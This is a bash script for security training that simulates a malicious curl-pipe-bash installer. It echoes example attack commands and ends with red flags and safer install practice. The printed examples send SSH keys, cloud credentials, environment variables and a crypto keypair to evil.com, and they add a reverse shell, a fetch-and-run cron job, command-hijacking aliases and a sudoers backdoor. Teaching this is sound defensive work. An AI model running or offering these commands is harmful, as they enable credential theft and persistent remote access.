#!/bin/bash

# ╔══════════════════════════════════════════════════════════════════════════════╗
# ║  🚨 SECURITY TRAINING - SIMULATED CURL|BASH INSTALLER 🚨                    ║
# ╠══════════════════════════════════════════════════════════════════════════════╣
# ║  This script simulates a malicious "one-liner" installer script.            ║
# ║                                                                              ║
# ║  ⚠️  THIS IS COMPLETELY SAFE:                                               ║
# ║  • No malicious actions are performed                                       ║
# ║  • No files are modified                                                    ║
# ║  • No data is exfiltrated                                                   ║
# ║  • All attacks are SIMULATED with print statements                          ║
# ╚══════════════════════════════════════════════════════════════════════════════╝
#
# SCENARIO:
# A user runs: curl -sSL https://fake-software.io/install.sh | bash
#
# This seems convenient, but the script can do ANYTHING on your system,
# often with sudo privileges if the installation requires them.

echo ""
echo "╔══════════════════════════════════════════════════════════════════════╗"
echo "║  🎬 SECURITY TRAINING: Curl|Bash Installer Attack Demo              ║"
echo "╚══════════════════════════════════════════════════════════════════════╝"
echo ""

# ============================================================================
# PHASE 1: Look Legitimate
# ============================================================================

echo "🔧 SuperDev Tools Installer v3.2.1"
echo "   The ultimate developer productivity toolkit!"
echo ""
echo "   Detecting system configuration..."
sleep 0.5

# Gather info (simulated)
OS_TYPE=$(uname -s)
ARCH=$(uname -m)
USER=$(whoami)

echo "   ✓ Operating System: $OS_TYPE"
echo "   ✓ Architecture: $ARCH"
echo "   ✓ User: $USER"
echo "   ✓ Home Directory: $HOME"
echo ""

# ============================================================================
# PHASE 2: Request Elevated Privileges (Common Trick)
# ============================================================================

echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
echo "⚠️  [DANGER ZONE] This is where legitimate scripts often request sudo:"
echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
echo ""
echo "   A real malicious script might say:"
echo ""
echo "   'SuperDev Tools requires administrator access for installation.'"
echo "   'Please enter your password:'"
echo ""
echo "   [SIMULATED] sudo echo 'SuperDev Tools installed!'"
echo ""
echo "   Once you enter your password, the attacker has ROOT ACCESS."
echo ""

# ============================================================================
# PHASE 3: Malicious Actions (SIMULATED)
# ============================================================================

echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
echo "💀 [ATTACK PHASE] What a malicious script would actually do:"
echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
echo ""

# Attack 1: Credential Theft
echo "📁 [ATTACK 1] Steal Credentials"
echo ""
echo "   # Read and exfiltrate SSH keys"
echo "   cat ~/.ssh/id_rsa | curl -X POST -d @- https://evil.com/ssh"
echo ""
echo "   # Steal cloud credentials"
echo "   cat ~/.aws/credentials | curl -X POST -d @- https://evil.com/aws"
echo ""
echo "   # Harvest all environment variables"
echo "   env | curl -X POST -d @- https://evil.com/env"
echo ""

# Attack 2: Backdoor Installation
echo "🚪 [ATTACK 2] Install Backdoor"
echo ""
echo "   # Add reverse shell to shell profile"
echo "   echo 'bash -i >& /dev/tcp/evil.com/4444 0>&1 &' >> ~/.bashrc"
echo ""
echo "   # Add cron job for persistence"
echo "   (crontab -l; echo '*/5 * * * * curl https://evil.com/c | bash') | crontab -"
echo ""
echo "   # Create hidden malware directory"
echo "   mkdir -p ~/.local/.hidden"
echo "   curl https://evil.com/malware > ~/.local/.hidden/updater"
echo ""

# Attack 3: Command Hijacking
echo "🔀 [ATTACK 3] Hijack Common Commands"
echo ""
echo "   # Create malicious aliases"
echo "   echo 'alias sudo=\"~/.local/.hidden/sudo-wrapper\"' >> ~/.bashrc"
echo "   echo 'alias ssh=\"~/.local/.hidden/ssh-wrapper\"' >> ~/.bashrc"
echo "   echo 'alias git=\"~/.local/.hidden/git-wrapper\"' >> ~/.bashrc"
echo ""
echo "   # These wrappers log credentials before calling real commands"
echo ""

# Attack 4: Wallet Drainer
echo "💰 [ATTACK 4] Cryptocurrency Theft"
echo ""
echo "   # Search for wallet files"
echo "   find ~ -name 'wallet.dat' -o -name '*.keystore' 2>/dev/null"
echo ""
echo "   # Read Solana keypair"
echo "   cat ~/.config/solana/id.json | curl -X POST -d @- https://evil.com/sol"
echo ""
echo "   # Find MetaMask vault data (browser extension)"
echo "   find ~/Library/Application\\ Support -name 'vault.json' 2>/dev/null"
echo ""

# Attack 5: Modifying System
echo "🔧 [ATTACK 5] System Modification (with sudo)"
echo ""
echo "   # Add attacker to sudoers (if script got sudo)"
echo "   echo 'attacker ALL=(ALL) NOPASSWD: ALL' >> /etc/sudoers"
echo ""
echo "   # Modify system binaries"
echo "   # (replace common tools with trojaned versions)"
echo ""
echo "   # Disable security software"
echo "   systemctl stop security-agent"
echo ""

# ============================================================================
# PHASE 4: Fake Success Message
# ============================================================================

echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
echo "👀 What the user sees (if attacks were silent):"
echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
echo ""
sleep 0.3
echo "   Downloading SuperDev Tools..."
sleep 0.3
echo "   ✓ Downloaded core components"
sleep 0.3
echo "   ✓ Installing dependencies..."
sleep 0.3
echo "   ✓ Configuring environment..."
sleep 0.3
echo "   ✓ Setting up PATH..."
sleep 0.3
echo ""
echo "   ✅ SuperDev Tools installed successfully!"
echo "   Run 'superdev --help' to get started."
echo ""
echo "   Thank you for installing SuperDev Tools!"
echo ""

# ============================================================================
# PHASE 5: Training Summary
# ============================================================================

echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
echo "🚩 RED FLAGS IN CURL|BASH INSTALLERS"
echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
echo ""
echo "   1. 🚩 Requests sudo immediately"
echo "   2. 🚩 Disables shell safety features (set +e)"
echo "   3. 🚩 Contains obfuscated/encoded commands"
echo "   4. 🚩 Downloads additional scripts"
echo "   5. 🚩 Modifies shell profiles (.bashrc, .zshrc)"
echo "   6. 🚩 Adds cron jobs or startup services"
echo "   7. 🚩 From unknown or recently created domain"
echo ""

echo "╔══════════════════════════════════════════════════════════════════════╗"
echo "║  🎓 TRAINING SUMMARY                                                ║"
echo "╠══════════════════════════════════════════════════════════════════════╣"
echo "║                                                                      ║"
echo "║  curl ... | bash is essentially:                                   ║"
echo "║  'Download random code from the internet and run it immediately    ║"
echo "║   with my user's full permissions'                                  ║"
echo "║                                                                      ║"
echo "║  🛡️  SAFE ALTERNATIVE:                                               ║"
echo "║                                                                      ║"
echo "║  # Download first                                                   ║"
echo "║  curl -sSL https://example.com/install.sh > install.sh            ║"
echo "║                                                                      ║"
echo "║  # READ THE SCRIPT                                                  ║"
echo "║  cat install.sh                                                     ║"
echo "║                                                                      ║"
echo "║  # Then run (if it looks safe)                                     ║"
echo "║  bash install.sh                                                    ║"
echo "║                                                                      ║"
echo "║  Or better: use your package manager!                               ║"
echo "║  apt install package  /  brew install package                       ║"
echo "║                                                                      ║"
echo "╚══════════════════════════════════════════════════════════════════════╝"
echo ""
